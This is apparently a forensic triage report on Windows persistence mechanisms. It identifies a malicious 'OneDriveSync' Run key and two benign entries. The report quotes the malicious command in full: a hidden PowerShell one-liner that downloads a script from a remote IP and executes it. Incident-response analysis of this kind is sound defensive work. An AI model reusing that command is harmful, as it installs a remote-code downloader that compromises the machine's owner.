## Persistence Findings

I found **3 persistence mechanisms**, including **1 high-severity malicious entry**:

### **HIGH SEVERITY (Malicious)**

1. **OneDriveSync** (Registry Run Key)
   - **Command:** `powershell.exe -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.147/s.ps1')"`
   - **Why it's malicious:** 
     - Masquerades as legitimate OneDrive sync under a trusted name
     - Uses PowerShell with `-nop` (no profile) and `-w hidden` (hidden window) to evade detection
     - `IEX` (Invoke-Expression) downloads and executes arbitrary PowerShell code from a remote IP
     - `198.51.100.147` is a suspicious IP address (not a legitimate Microsoft domain)
     - Last modified: 2026-03-14 22:58:03

### **LEGITIMATE (Low Risk)**

2. **SecurityHealth** (Registry Run Key)
   - **Command:** `%windir%\system32\SecurityHealthSystray.exe`
   - Standard Windows system entry for the Security Health tray icon

3. **MicrosoftEdgeUpdateTaskMachineCore** (Scheduled Task)
   - Standard Microsoft Edge automatic update mechanism

### **Important Limitation**
The scanner could not fully examine:
- **User-specific Run keys** (NTUSER.DAT hive not found in evidence)
- **Windows Services** (SYSTEM.services.csv not available)

If NTUSER.DAT files exist, they should be extracted and examined, as attackers often plant Run keys in user hives. The command on **OneDriveSync** is a clear indicator of compromise—this is a C2 downloader or malware installer.